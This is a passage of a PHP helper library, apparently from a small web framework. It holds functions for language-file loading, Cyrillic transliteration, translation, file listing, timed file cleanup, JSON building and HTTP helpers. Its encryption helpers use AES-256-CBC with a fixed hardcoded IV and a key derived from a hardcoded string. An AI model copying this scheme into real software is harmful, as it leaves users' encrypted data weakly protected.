			if (isset($file['id']) && isset($file['path'])) { 
				$res[$file['id']] = ''; 
				if ($full) {
					ob_start();
					include($file['path']);
					//$content = ob_get_contents();
					if (isset($onrLanguage)) { $res[$file['id']] = $onrLanguage; }
					else if (isset($language)) { $res[$file['id']] = $language; }
					$res[$file['id']]['languageName'] = $file['id'];
					if (isset($params['languageNames']) && is_array($params['languageNames'])) { 
						if (isset($params['languageNames'][$file['id']])) { $res[$file['id']]['languageName'] = $params['languageNames'][$file['id']]; }
						$res[$file['id']] = array_merge($res[$file['id']], $params['languageNames']);
					}
					ob_end_clean();
				}
			}
		}
	}
	unset($list);
	return $res;
}// onrGetLanguages



function onrLanguage($code='', $dir='', $params=array()) {
	$res = array();
	if (!is_string($code)) { $code = ''; }
	if (!is_string($dir)) { $dir = ''; }
	if ($dir && !is_dir($dir)) { $dir = ''; }
	$type = 'php';
	$sysDir = onrSysDir();
	if (!is_array($params) || empty($params)) {
		global $onrParams;
		$params = $onrParams;
	}
	if (empty($code)) {
		global $onrConfig;
		if (is_array($onrConfig) && isset($onrConfig['language']) && is_string($onrConfig['language'])) {
			$code = $onrConfig['language'];
		} else {
			return array();
			//$code = onrLanguageCode($params); !!!!!
		}
	}
	if (!empty($code)) {
		if (empty($dir) || !is_string($dir)) {
			if (isset($params['catalogs']) && is_array($params['catalogs']) && isset($params['catalogs']['language']) && is_string($params['catalogs']['language'])) { $dir = $params['catalogs']['language']; }
			if (empty($dir)) { $dir = 'language'; }
			if (file_exists($sysDir . $dir . OR_DIRECTORY_SEPARATOR . $code . '.' . $type)) {
				ob_start();
				include($sysDir . $dir . OR_DIRECTORY_SEPARATOR . $code . '.' . $type); 
				if (isset($onrLanguage)) { $res = $onrLanguage; }
				else if (isset($language)) { $res = $language; }
				ob_end_clean();
			}
		} else {
			if (file_exists($dir . OR_DIRECTORY_SEPARATOR . $code . '.' . $type)) {
				ob_start();
				include($dir . OR_DIRECTORY_SEPARATOR . $code . '.' . $type);
				if (isset($onrLanguage)) { $res = $onrLanguage; }
				else if (isset($language)) { $res = $language; }
				ob_end_clean();				
			}
		}
	}
	if (isset($params['translate']) && is_array($params['translate']) && !empty($params['translate'])) {
		$res = array_merge($res, $params['translate']);
	}
	if (isset($params['languageNames']) && is_array($params['languageNames'])) {
		if (isset($params['languageNames'][$code])) { $res['languageName'] = $params['languageNames'][$code]; }
		$res = array_merge($res, $params['languageNames']);
	}
	$res['languageName'] = $code;
	return $res;
}// onrLanguage



function onrTranslit($str='') {
	if (!is_string($str) || empty($str)) { return ''; }
	$cyr = array('А', 'Б', 'В', 'Г', 'Д', 'Е', 'Ё', 'Ж', 'З', 'И', 'Й', 'К', 'Л', 'М', 'Н', 'О', 'П', 'Р', 'С', 'Т', 'У', 'Ф', 'Х', 'Ц', 'Ч', 'Ш', 'Щ', 'Ъ', 'Ы', 'Ь', 'Э', 'Ю', 'Я', 'а', 'б', 'в', 'г', 'д', 'е', 'ё', 'ж', 'з', 'и', 'й', 'к', 'л', 'м', 'н', 'о', 'п', 'р', 'с', 'т', 'у', 'ф', 'х', 'ц', 'ч', 'ш', 'щ', 'ъ', 'ы', 'ь', 'э', 'ю', 'я');
	$lat = array('A', 'B', 'V', 'G', 'D', 'E', 'Yo', 'Zh', 'Z', 'I', 'Y', 'K', 'L', 'M', 'N', 'O', 'P', 'R', 'S', 'T', 'U', 'F', 'H', 'C', 'Ch', 'Sh', 'Sch', 'Y', 'Y', 'Y', 'E', 'Yu', 'Ya', 'a', 'b', 'v', 'g', 'd', 'e', 'yo', 'zh', 'z', 'i', 'y', 'k', 'l', 'm', 'n', 'o', 'p', 'r', 's', 't', 'u', 'f', 'h', 'c', 'ch', 'sh', 'sch', 'y', 'y', 'y', 'e', 'yu', 'ya');
	return str_replace($cyr, $lat, $str);
}// onrTranslit



function onrBackTranslit($str='') {
	if (!is_string($str) || empty($str)) { return ''; }
	$cyr = array('А', 'Б', 'В', 'Г', 'Д', 'Е', 'Ё', 'Ж', 'З', 'И', 'Й', 'К', 'Л', 'М', 'Н', 'О', 'П', 'Р', 'С', 'Т', 'У', 'Ф', 'Х', 'Ц', 'Ч', 'Ш', 'Щ', 'Ъ', 'Ы', 'Ь', 'Э', 'Ю', 'Я', 'а', 'б', 'в', 'г', 'д', 'е', 'ё', 'ж', 'з', 'и', 'й', 'к', 'л', 'м', 'н', 'о', 'п', 'р', 'с', 'т', 'у', 'ф', 'х', 'ц', 'ч', 'ш', 'щ', 'ъ', 'ы', 'ь', 'э', 'ю', 'я');
	$lat = array('A', 'B', 'V', 'G', 'D', 'E', 'Yo', 'Zh', 'Z', 'I', 'Y', 'K', 'L', 'M', 'N', 'O', 'P', 'R', 'S', 'T', 'U', 'F', 'H', 'C', 'Ch', 'Sh', 'Sch', 'Y', 'Y', 'Y', 'E', 'Yu', 'Ya', 'a', 'b', 'v', 'g', 'd', 'e', 'yo', 'zh', 'z', 'i', 'y', 'k', 'l', 'm', 'n', 'o', 'p', 'r', 's', 't', 'u', 'f', 'h', 'c', 'ch', 'sh', 'sch', 'y', 'y', 'y', 'e', 'yu', 'ya');
	$a = array('Action', 'East', 'new', 'New', 'Auto', 'auto', 'Plus', 'plus', 'Home', 'home', 'Europe', 'Club', 'club', 'vision', 'Vision', 'Euro');
	$b = array('Экшн', 'Ист', 'нью', 'Нью', 'Авто', 'авто', 'Плюс', 'плюс', 'Хоум', 'хоум', 'Европа', 'Клуб', 'клуб', 'вижн', 'Вижн', 'Евро');
	$l = array('yo', 'zh', 'ch', 'sh', 'sch', 'yu', 'ya', 'Yo', 'Zh', 'Ch', 'Sh', 'Sch', 'Yu', 'Ya', 'ts', 'Ts', 'x', 'X', 'w', 'W', 'oo', 'j', 'J');
	$c = array('ё', 'ж', 'ч', 'ш', 'щ', 'ю', 'я', 'Ё', 'Ж', 'Ч', 'Ш', 'Щ', 'Ю', 'Я', 'ц', 'Ц', 'кс', 'Кс', 'в', 'В', 'у', 'й', 'Й');
	$res = str_replace($a, $b, $str);
	$res = str_replace($l, $c, $res);
	$res = str_replace($lat, $cyr, $res);
	return $res;
}// onrTranslit



function onrLatin($str='') {
	if (!is_string($str) || empty($str)) { return false; }
	$remove = array('/', '\\', '*', '(', ')', '{', '}', '[', ']', '?', '!', '|', '+', '$', '&', '=', '-', '^', '%', '#', '@', '"', "'", '.', ':', ',', '`', ';', '<', '>', '_', '~', "\r", "\n", chr(13), chr(10), PHP_EOL);
	$string = str_replace($remove, '', $str);
	if (!preg_match('/[^a-z 0-9]/iu', $string)){ return true; }
	return false;
}// onrLatin



function onrInsertStr($str='', $insertStr='') {
	if (!is_string($str) || empty($str)) { return ''; }
	if (is_object($insertStr) || is_array($insertStr)) { $insertStr = ''; } 
	if ($insertStr === 0 || $insertStr === '0') { $insertStr = '[~NULL~]'; }
	$res = $str;
	if (!empty($insertStr)) { 
		if (strpos($res, '%s')) {
			$res = str_replace('%s', $insertStr, $res); 
		} else {
			$res = $res . ' ' . $insertStr;
		}
		$res = str_replace('[~NULL~]', '0', $res); 
	} else { 
		$res = str_replace('%s', '', $res); 
	}
	return $res;
}// onrInsertStr



function onrTranslate($str='', $insertStr='', $language=array(), $call=0) {
	$call = $call + 1;
	if (is_array($str) && !empty($str)) { return onrTranslateData($str); }
	if (!is_string($str) || empty($str)) { return ''; }
	if ($insertStr === 0 || $insertStr === '0') { $insertStr = '[~NULL~]'; }
	if (!onrLatin($str)) { 
		$str = onrInsertStr($str, $insertStr);
		return $str; 
	}
	if (is_array($insertStr)) { $language = $insertStr; $insertStr = ''; }
	if (is_object($insertStr)) { $insertStr = ''; }
	if (empty($language)) {
		global $onrParams;
		$language = onrLanguage(false, false, $onrParams); 
	}
	
	if (empty($language)) { 
		$str = onrInsertStr($str, $insertStr);
		return $str;  
	}
	
	$res = $str;
	//if (array_key_exists($str, $language)) { }
	if (isset($language[$str]) && !empty($language[$str]) && is_string($language[$str])) { 
		$res = $language[$str]; 
	} else {
		foreach ($language as $key => $value) {
			$find = mb_strtolower($str, 'UTF-8');
			$key = mb_strtolower($key, 'UTF-8');
			if (!empty($value) && is_string($value) && $key == $find) {
				$res = $value; break;
			}
		}
	}
	
	if (mb_strtolower($res, 'UTF-8') == mb_strtolower($str, 'UTF-8') && strpos($str, ' ') && $call < 9) {
		$a = explode(' ', $res);
		$c = 0;
		$word = '';
		foreach ($a as $v) { $c++;
			$r = onrTranslate($v, '', $language, $call) . ' ';
			if ($c > 1) { 
				$cr = mb_strtolower($r, 'UTF-8');
				$cr = mb_trim($cr, 'UTF-8');
				$cv = mb_strtolower($v, 'UTF-8');
				$cv = mb_trim($cv, 'UTF-8');
				if ($cr != $cv) { $r = mb_strtolower($r, 'UTF-8'); }
			}
			$word .= $r; 
		}
		$res = mb_trim($word, 'UTF-8');
		$call = 0;
	}
	
	if (!empty($insertStr)) { $res = onrInsertStr($res, $insertStr); }
	$res = preg_replace('| +|', ' ', $res);
	$res = mb_trim($res, 'UTF-8');
	return $res; 
}// onrTranslate



function onrTranslateData($data=array(), $code='') {
	if (is_string($data) || onrIsString($data)) { return $data; }
	if (onrEmpty($data)) { return ''; }
	if (is_object($data)) { $data = onrObjToArray($data); }
	if (empty($code)) {
		global $onrParams;
		$code = onrLanguageCode($onrParams); 
	}
	if (is_array($data)) { 
		if (isset($data[$code]) && is_string($data[$code])) { return $data[$code]; }
		foreach ($data as $k => $v) {
			if (!empty($v) && is_string($v)) { return $v; }
		}
	}
	return ''; 
}// onrTranslateData




function onrDisplayStr($str='', $params=array()) {
	if ($str === 0) { return 0; }
	if (!onrIsString($str) || onrEmpty($str)) { return ''; }
	$str = (string)$str;
	$br = '[~BR~]';
	if (is_array($params) && isset($params['replaces']) && is_array($params['replaces'])) {
		if (isset($params['replaces']['br']) && is_string($params['replaces']['br'])) {
			$br = $params['replaces']['br'];
		}
	}
	$str = str_replace($br, MY_PHP_EOL, $str);
	$str = onrAbsoluteUrl($str, $params);
	return $str;
}// onrDisplayStr




function onrRemoveBr($str='', $r='') {
	if ($str === 0) { return 0; }
	if (!onrIsString($str) || onrEmpty($str)) { return ''; }
	if (!onrIsString($r)) { $r = ''; }
	$str = (string)$str;
	$str = str_replace(array(MY_PHP_EOL, chr(13), chr(10), chr(9), "\r", "\n", "\t"), $r, $str);
	return $str;
}// onrRemoveBr



function onrLineBreak($str, $decode=false, $r='', $params=array()) {
	if (!onrIsString($str)) { return $str; }
	if (onrEmpty($str)) { return ''; }
	$str = (string)$str;
	if ($decode === true) {
		$str = str_replace(array('<br />', '<br/>', '<br>', '<BR>', '<BR />', '<BR/>', '<Br>', '<Br />', '<Br/>', '<bR>', '<bR />', '<bR/>'), MY_PHP_EOL, $str);
		$str = str_replace(array('&nbsp;&nbsp;&nbsp;&nbsp;', '&#9;'), chr(9), $str);
		if (!empty($r) && is_string($r)) { $str = str_replace($r, MY_PHP_EOL, $str); }
	} else {
		$str = str_replace(MY_PHP_EOL, '<br>', $str);
		$str = str_replace(array(chr(9), "\t", '&nbsp;&nbsp;&nbsp;&nbsp;'), '&#9;', $str);
		$str = str_replace(array(chr(13), chr(10), chr(9), "\r", "\n", "\t"), '', $str);
	}
	return $str;
}// onrLineBreak



function onrArrayLineBreak($array=array(), $decode=false) {
	$res = array();
	$array = (array)$array;
		foreach($array as $key => $val) {
			if (is_array($val) || is_object($val)) {
				$res[$key] = onrArrayLineBreak($val, $decode);
			} else {
				if (is_string($val)) { 
					$res[$key] = onrLineBreak($val); 
				} else { 
					$res[$key] = $val; 
				}
			}   	
		}
	return $res;  
}// onrArrayLineBreak



function onrHash($val='') {
	if (empty($val)) { return ''; }
	$val = onrToString($val);
	$salt = mb_substr($val, 0, 2, 'UTF-8');
	$salt = sha1($salt);
	$val = sha1($val);
	return crypt($val, $salt);
}// onrHash



function onrSalt() {
	$res = 'OnRiv-2.1-2022';
	$res = onrHash($res);
	return $res;
}// onrSalt



function onrEncrypt($str='', $salt='') {
	if (empty($salt)) { $salt = onrSalt(); }
	$encryptionMethod = "AES-256-CBC";
	$iv = '';
	if (empty($iv)) { $iv = 'z4lAq2o8tJa3e4aI'; }
	return openssl_encrypt($str, $encryptionMethod, $salt, 0, $iv);
}// onrEncrypt
	 
function onrDecrypt($str='', $salt='') {
	if (empty($salt)) { $salt = onrSalt(); }
	$encryptionMethod = "AES-256-CBC";
	$iv = '';
	if (empty($iv)) { $iv = 'z4lAq2o8tJa3e4aI'; }
	return openssl_decrypt($str, $encryptionMethod, $salt, 0, $iv);
}// onrDecrypt



function onrCryptName($name, $decrypt=false) {
	if (empty($name) || !onrIsString($name)) { $name = microtime(); }
	if (!empty($decrypt)) {
		$id = str_replace(array('!','-','_'), array('/','+','='), $name);
		$id = onrDecrypt($id);
		return $id;
	}
	$id = onrEncrypt($name);
	$id = str_replace(array('/','+','='), array('!','-','_'), $id);
	return $id;
}// onrCryptName



function onrFileCatalog($path='') {
	$res = array('name' => '', 'path' => '', 'lastmod' => '');
	if (!empty($path)) {
		$arr = explode(OR_DIRECTORY_SEPARATOR, $path);
		if (isset($arr[count($arr)-2])) { $res['name'] = $arr[count($arr)-2]; } 
		array_pop($arr);
		$res['path'] = onrImplode(OR_DIRECTORY_SEPARATOR, $arr);
		$res['lastmod'] = filectime($res['path']);
	}
	return $res;
}// onrFileCatalog



function onrFilesList($dir, $type='', $sort='', $to=true, $recurse=false, $exclude='') {

	$dirs = array();
	if (!empty($dir) && is_array($dir)) { $dirs = $dir; }
	if (!empty($dir) && is_string($dir)) {
		$dir = preg_replace('/\s/', '', $dir);
		$dirs = explode(',', $dir);
		if (!empty($dirs)) { 
			$dirs = array_diff($dirs, array(''));
			$dirs = array_unique($dirs);	
		}
	} 
	
	if (empty($dirs)) { $dirs = array('.' . OR_DIRECTORY_SEPARATOR); }
	
	$sort_va = array('name', 'size', 'lastmod', 'type');
	if (!in_array($sort, $sort_va)) {$sort = '';}

	$or_files = array();
	$or_dirs = array();

	$or_empty = array( 
	   '0' => array(
			'id' => '',
			'name' => '',
			'path' => '',
			'size' => '',
			'date' => '',
			'time' => '',
			'type' => '',
			'lastmod' => '',
			'error' => 'empty'
		)
	);

	$types = array();
	if (!empty($type)){
		if (is_string($type)) {
			$type = preg_replace('/\s/', '', $type);
			$types = explode(',', $type);
			if (!empty($types)) { $types = array_diff($types, array('')); }
			$nt = array();
			foreach($types as $n => $t) {
				$nt[$n] = str_replace('.', '', $t);
			}
			$types = $nt;
		} else {
			$types = $type;
		}
	}

	$excludes = array();
	if (is_array($exclude)) { $excludes = $exclude; } else {
		if (!empty($exclude)){
			$exclude = preg_replace('/\s/', '', $exclude);
			$excludes = explode(',', $exclude);
			if (!empty($excludes)) { $excludes = array_diff($excludes, array('')); }
		}
	}

	$or_objects = array();

	foreach ($dirs as $tdir) {

		if (file_exists($tdir) && is_dir($tdir) && is_readable($tdir)) {

			if ($recurse === true) {
				$or_objects = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($tdir), RecursiveIteratorIterator::SELF_FIRST);
			} else {
				$or_objects = new IteratorIterator(new DirectoryIterator($tdir));
			}

			foreach ($or_objects as $path => $object) {
				
			$path = str_replace('\\', '/', $path);
			if ($object->getFilename()=='..' || $object->getFilename()=='.') continue;

			if ($recurse === false) { $path = $tdir . OR_DIRECTORY_SEPARATOR . $object->getFilename(); }
			$path = str_replace('//', '/', $path);

			$namea = explode(OR_DIRECTORY_SEPARATOR, $path);
			$name = array_pop($namea);
			$baseName = '';
			if (strpos($name, '.')) {
				$type_a = explode('.', $name);
				$type_file = array_pop($type_a);
				$baseName = str_replace('.'.$type_file, '', $name);
			}

			if ($object->isDir()) { // is dir
			   
				if (!in_array($name, $excludes) && in_array('dir', $types)) {
					$or_dirs[] = array(
						'id' => $name,
						'name' => $name,
						'path' => $path,
						'size' => filesize($path),
						'date' => date ("Y-m-d", filectime($path)),
						'time' => date ("H:i:s", filectime($path)),
						'type' => 'dir',
						'lastmod' => filectime($path)
					);
				}
				
			} else { // is file
			  
			  if (!preg_match("/\index.php$/", $path)) { //exclude index.php
			  
				$id = '';
				$type_file = '';
				if (strpos($name, '.')) {
					$type_a = explode('.', $name);
					$type_file = array_pop($type_a);
				}
				$id = $baseName;
				$ref = onrFileCatalog($path);
				
				if (!in_array($name, $excludes) && !in_array($ref, $excludes)) {
				
					if (!empty($types)) {
						
						if (in_array($type_file, $types)) {
							$or_files[] = array(
								'id' => $id,
								'name' => $name,
								'path' => $path,
								'size' => filesize($path),
								'date' => date ("Y-m-d", filemtime($path)),
								'time' => date ("H:i:s", filemtime($path)),
								'type' => $type_file,
								'mime' => mime_content_type($path),
								'lastmod' => filemtime($path),
								'catalog' => $ref
							);
						}// type
					
					} else { 
					
						$or_files[] = array(
							'id' => $id,
							'name' => $name,
							'path' => $path,
							'size' => filesize($path),
							'date' => date ("Y-m-d", filemtime($path)),
							'time' => date ("H:i:s", filemtime($path)),
							'type' => $type_file,
							'mime' => mime_content_type($path),
							'lastmod' => filemtime($path),
							'catalog' => $ref
						);
					
					}// types
				
				}// exclude
				
			  }// exclude index.php
			  
			}// is file

		}// foreach or_objects

		} else { return $or_empty; exit; }// file_exists

	}// foreach dirs

	if (!empty($sort) && function_exists('onrMultisort')) {
		$or_dirs = onrMultisort($or_dirs, $sort, $to);
		$or_files = onrMultisort($or_files, $sort, $to);
	}

	return array_merge($or_dirs, $or_files);
}// onrFilesList



function onrAutoClear($dir='', $time=array(), $type='json') {
	if (empty($dir) || empty($type)) { return false; }
	if (!is_dir($dir)) { return false; }
	
	$files = onrFilesList($dir, $type);
	if (isset($files[0]) && isset($files[0]['error'])) { return false; }
	$res = false;
	$seconds = false;
	$minutes = false;
	$hours = false;
	$days = false;
	$months = false;
	$years = false;
	if (isset($time['seconds']) && (int)$time['seconds'] > 0) { $seconds = (int)$time['seconds']; }
	if (isset($time['minutes']) && (int)$time['minutes'] > 0) { $minutes = (int)$time['minutes']; }
	if (isset($time['hours']) && (int)$time['hours'] > 0) { $hours = (int)$time['hours']; }
	if (isset($time['days']) && (int)$time['days'] > 0) { $days = (int)$time['days']; }
	if (isset($time['months']) && (int)$time['months'] > 0) { $months = (int)$time['months']; }
	if (isset($time['years']) && (int)$time['years'] > 0) { $years = (int)$time['years']; }
	if (!$seconds && !$minutes && !$hours && !$days && !$months && !$years) { $minutes = 30; }
	$thisTime = time();
	foreach ($files as $i => $file) {
		if (isset($file['lastmod']) && (int)$file['lastmod'] > 0 && isset($file['path']) && !empty($file['path'])) {
			
			$fileTime = $file['lastmod'];
			if ($seconds) { $fileTime = strtotime("+$seconds seconds", $fileTime); }
			if ($minutes) { $fileTime = strtotime("+$minutes minutes", $fileTime); }
			if ($hours) { $fileTime = strtotime("+$hours hours", $fileTime); }
			if ($days) { $fileTime = strtotime("+$days days", $fileTime); }
			if ($months) { $fileTime = strtotime("+$months months", $fileTime); }
			if ($years) { $fileTime = strtotime("+$years years", $fileTime); }
			
			if ($thisTime > $fileTime) { 
				if (is_dir($file['path'])) { onrDeleteDir($file['path']); } 
				if (is_file($file['path'])) { unlink($file['path']); } 
				$res = true;
			}
		}
	}
	unset($files);
	return $res;
}



function onrOrdersAutoClear($dir='', $time=array(), $type='json') {
	if (empty($dir) || empty($type)) { return false; }
	if (!is_dir($dir)) { return false; }
	
	$files = onrFilesList($dir, $type);
	if (isset($files[0]) && isset($files[0]['error'])) { return false; }
	$res = false;
	$seconds = false;
	$minutes = false;
	$hours = false;
	$days = false;
	$months = false;
	$years = false;
	if (isset($time['seconds']) && (int)$time['seconds'] > 0) { $seconds = (int)$time['seconds']; }
	if (isset($time['minutes']) && (int)$time['minutes'] > 0) { $minutes = (int)$time['minutes']; }
	if (isset($time['hours']) && (int)$time['hours'] > 0) { $hours = (int)$time['hours']; }
	if (isset($time['days']) && (int)$time['days'] > 0) { $days = (int)$time['days']; }
	if (isset($time['months']) && (int)$time['months'] > 0) { $months = (int)$time['months']; }
	if (isset($time['years']) && (int)$time['years'] > 0) { $years = (int)$time['years']; }
	if (!$seconds && !$minutes && !$hours && !$days && !$months && !$years) { $minutes = 30; }
	$thisTime = time();
	foreach ($files as $i => $file) {
		if (isset($file['lastmod']) && (int)$file['lastmod'] > 0 && isset($file['path']) && !empty($file['path'])) {
			
			$fileTime = $file['lastmod'];
			$logFileTime = $fileTime;
			if ($type == 'dir' && isset($file['id']) && onrCheckDate($file['id'])) { $fileTime = strtotime($file['id']); $logFileTime = $fileTime; }
			if ($seconds) { $fileTime = strtotime("+$seconds seconds", $fileTime); }
			if ($minutes) { $fileTime = strtotime("+$minutes minutes", $fileTime); }
			if ($hours) { $fileTime = strtotime("+$hours hours", $fileTime); }
			if ($days) { $fileTime = strtotime("+$days days", $fileTime); }
			if ($months) { $fileTime = strtotime("+$months months", $fileTime); }
			if ($years) { $fileTime = strtotime("+$years years", $fileTime); }
			
			//ag_log('time: ' . date('d.m.Y', $logFileTime) . 'shift time: ' . date('d.m.Y', $fileTime));
			
			if ($thisTime > $fileTime) { 
				//ag_log('time: ' . date('d.m.Y', $logFileTime) . 'shift time: ' . date('d.m.Y', $fileTime));
				if (is_dir($file['path'])) { onrDeleteDir($file['path']); } 
				if (is_file($file['path'])) { unlink($file['path']); } 
				$res = true;
			}
		}
	}
	unset($files);
	return $res;
}// onrOrdersAutoClear



function onrGetFileSize($file) {
	if(empty($file) || !empty($file) && !file_exists($file)) { return "File not found"; }

	$filesize = filesize($file);
	
	if($filesize > 1024) {
		$filesize = ($filesize/1024);
		if($filesize > 1024) {
			$filesize = ($filesize/1024);
			if($filesize > 1024) {
				$filesize = ($filesize/1024);
				$filesize = round($filesize, 1);
				return $filesize." Gb";
			} else {
				$filesize = round($filesize, 1);
				return $filesize." Mb";
			}
		} else {
			$filesize = round($filesize, 1);
			return $filesize." Kb";
		}
	} else {
		$filesize = round($filesize, 1);
		return $filesize." b";
	}
}// onrGetFileSize



function onrGetImageSize($file='', $width=0, $height=0, $types=array()) {
	$res = array('width' => 0, 'height' => 0);
	if (onrEmpty($file) || !is_string($file)) { return $res; }
	if (strpos($file, '?') !== false) {
		$a = explode('?', $file);
		if ($a[0]) { $file = $a[0]; }
	}
	$ext = onrExt($file);
	if (empty($types) || !is_array($types)) {
		$types = array('jpeg','jpg','bmp','svg','png','gif','webp','php');
	}
	if (!in_array($ext, $types)) { return $res; }
	if (strpos($file, 'http') !== 0 && !file_exists($file)) { return $res; }
	$xml = '';
	if ($ext == 'php' && file_exists($file)) {
		//ob_start();
		//include($file);
		//$xml = ob_get_contents();
		//ob_end_clean();
		$url = onrUrl();
		$a = explode('..' . OR_DIRECTORY_SEPARATOR, $file);
		if (!empty($a) && sizeof($a) > 1) {
			$a = array_diff($a, array(''));
			$file = array_pop($a);
			$file = '..' . OR_DIRECTORY_SEPARATOR . $file;
		}
		if (strpos($file, '..' . OR_DIRECTORY_SEPARATOR) === 0) {
			$file = str_replace('..' . OR_DIRECTORY_SEPARATOR, $url['main'], $file);
		} else {
			$file = $url['main'] . $file;
		}
		$ext = 'svg';
	}
	if ($ext == 'svg') {
		if (empty($xml)) { $xml = file_get_contents($file); }
		if (onrEmpty($xml)) { return $res; }
		if (!is_string($xml)) { return $res; }
		if (substr($xml, 0, 4) != "<svg" && substr($xml, 0, 5) != "<?xml") { return $res; }
		$xmlget = simplexml_load_string($xml);
		$xmlattributes = $xmlget->attributes();
		if ($xmlattributes->width && $xmlattributes->height) {
			$res['width'] = (int) $xmlattributes->width; 
			$res['height'] = (int) $xmlattributes->height;
		} else if ($xmlattributes->viewBox) {
			$vb = (string) $xmlattributes->viewBox;
			$a = explode(' ', $vb);
			if (isset($a[2]) && isset($a[3])) {
				$res['width'] = (int) $a[2]; 
				$res['height'] = (int) $a[3];
				$res['width'] = round($res['width']);
				$res['height'] = round($res['height']);
			}
		}
	} else {
		$file = str_replace(' ', '%20', $file);
		$size = getimagesize($file);
		if ($size && is_array($size) && isset($size[0]) && isset($size[1])) {
			$res['width'] = (int) $size[0]; 
			$res['height'] = (int) $size[1];
		}
	}
	if ($res['width'] && $res['height'] && (int)$width) {
		$res['height'] = round(($res['height'] * (int)$width) / $res['width']);
		$res['width'] = (int)$width;
	} else if ($res['width'] && $res['height'] && (int)$height) {
		$res['width'] = round($res['width'] / ($res['height'] / (int)$height));
		$res['height'] = (int)$height;
	}
	return $res;
}// onrGetImageSize



function onrIsJson($data='') {
	if (empty($data)) { return false; }
	if (!is_string($data)) { return false; }
	if (isset($data[0]) && substr($data, -1) == '}' && $data[0] == '{' || isset($data[0]) && substr($data, -1) == ']' && $data[0] == '[') { 
		if (json_decode($data, true)) { return true; }
	}
	
	return false;
}// onrIsJson



function onrJsonToArray($data='', $decode=false, $params=array()) {
	if (!is_string($data)) { return onrHtmlData($data); }
	if (is_numeric($data)) { return $data; }
	$r = '';
	if (is_array($params) && isset($params['replaces']) && isset($params['replaces']['br']) && !empty($params['replaces']['br']) && is_string($params['replaces']['br'])) {
		$r = $params['replaces']['br'];
	}
	$data = onrLineBreak($data, false, $r); 
	if ($data == '{}' || $data == '[]') { return array(); }
	if (substr($data, -1) == '}' && $data[0] == '{' || substr($data, -1) == ']' && $data[0] == '[') { 
		if (is_string($data) && $d = json_decode($data, true)) { 
			$data = $d; 
			$data = onrHtmlData($data);
			if ($decode) { $data = json_encode($data, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE); }
		}
	} else {
		$data = onrHtmlData($data);
	}
	
	return $data;
}// onrJsonToArray



function onrToJson($data='', $params=array()) {
	$res = onrJsonToArray($data, false, $params);
	if (!is_array($data)) { $res = '{}'; }
	return $res;
}// onrToJson



function onrJson($array=array(), $params=array()) {
	$return = '';
	if ($array) {
		if (is_object($array)) { $array = onrObjToArray($array); }
		$count = 0;
		foreach ($array as $k => $v) { $count++;
			$end = ',';
			if (count($array) == $count) { $end = ''; }
			if ($v === true) { $v = 'true'; }
			if (is_array($v)) {
				$return .= '"' . $k . '":' . onrJson($v, $params) . '' . $end;
			} else {
				if ($v === true) { $v = 'true'; }
				if ($v === '{}' || $v === '[]') { $v = ""; } /* X3 */
				$jsonStr = onrIsJson($v);
				
				if ($jsonStr === false) {
					if (is_string($v)) {
						if (strpos($v, '<') !== false || strpos($v, '"') !== false || strpos($v, "'") !== false) { 
							$v = htmlspecialchars($v, ENT_QUOTES, 'UTF-8'); 
							$v = str_replace(array(MY_PHP_EOL, chr(13), chr(10), chr(9), "\r", "\n", "\t"), '', $v);
							$v = onrBackSlash($v);
						} 
					}
					
					if ($v === true) { $v = 'true'; }
					else if ($v === false) { $v = 'false'; }
					else if ($v === null) { $v = 'null'; }
					else if ($v === 0 || $v === '0') { $v = 0; }
					else if (is_float($v)) { }
					
					else if (is_numeric($v)) {
						
						if (strpos($v, '+') !== false) { 
							$v = '"' . $v . '"'; 
						} else {
							
							if ((int)$v === 0) { 
								if (floatval($v) !== 0) { $v = floatval($v); } else { $v = 0; }
							} else {
								$v = floatval($v);
							}
							
						}
						
					}
					
					else if (is_string($v) && $v != 'true') { 
						$v = str_replace(array(MY_PHP_EOL, chr(13), chr(10), chr(9), "\r", "\n", "\t"), '', $v);
						$v = onrBackSlash($v);
						$v = '"' . $v . '"'; 
					}
				}
				
				$return .= '"' . $k . '":' . $v . $end;  
			}
		}
	}
	$return = '{'.$return.'}';
	$return = str_replace(array(MY_PHP_EOL, chr(13), chr(10), chr(9), "\r", "\n", "\t"), '', $return);
	return $return;
}// onrJson




function onrFinalData($data=array()) {
	if (is_array($data) && !empty($data) || is_object($data) && !empty($data)) {
		$data = onrJson($data);
		if (is_string($data) && $d = json_decode($data, true)) {
			return $d;
		} else {
			//echo '<strong>Invalid JSON:</strong> <hr />'; print_r($data);
			return array('error' => 'Invalid JSON');
		}
	}
	return array('error' => 'No data');
}// onrFinalData



function onrParseHeaders($raw_headers) {
	if (function_exists('http_parse_headers')) {
		return http_parse_headers($raw_headers);
	} else {
		$key = '';
		$headers = array();
		$a = array();
		if (is_string($raw_headers)) {
			$a = explode("\n", $raw_headers);
		}
		foreach ($a as $i => $h) {
			if (!empty($h) && is_string($h)) {
				$h = explode(':', $h, 2);
				if (isset($h[1])) {
					if (!isset($headers[$h[0]])) {
						$headers[$h[0]] = trim($h[1]);
					} else if (is_array($headers[$h[0]])) {
						$headers[$h[0]] = array_merge($headers[$h[0]], array(trim($h[1])));
					} else {
						$headers[$h[0]] = array_merge(array($headers[$h[0]]), array(trim($h[1])));
					}
					$key = $h[0];
				} else {
					if (substr($h[0], 0, 1) == "\t") {
						$headers[$key] .= "\r\n\t" . trim($h[0]);
					} else if (!$key) {
						$headers[0] = trim($h[0]);
					}
				}
			}
		}
		return $headers;
	}
}// onrParseHeaders



function onrCurlGetContent($data) {
	if (onrEmpty($data)) { return null; }
	list($header, $foo)  = explode("\r\n\r\n", $data);
	list($foo, $content) = explode($header, $data);
	return substr($content, 4);
}// onrCurlGetContent



function onrCurlGetHeaders($data) {
	if (onrEmpty($data)) { return null; }
	list($header, $foo)  = explode("\r\n\r\n", $data);
	list($foo, $content) = explode($header, $data);
		return $header;
}// onrCurlGetHeaders



function onrCurl($params=array()) {
	$data_string = '';
	$res = array();
	$res['content'] = false;
	$res['headers'] = false;
	
	if (empty($params) || !empty($params) && !is_array($params)) { return $res; }
	
	if (isset($params['count'])) { $params['count'] = (int)$params['count']; }
	if (!isset($params['count'])) { $params['count'] = 0; }
	if ($params['count'] >= 7) { $res['error'] = 'exceeded the number of redirects'; return $res; }
	
	$url = '';
	$req = array();
	$method = 'GET';
	$token = '';
	$contentType = 'application/x-www-form-urlencoded; charset=utf-8\r\n';
	
	foreach ($params as $key => $value) {
		if ($key == 'url' && !empty($value) && is_string($value) && strpos($value, 'http') === 0) { $url = $value; }
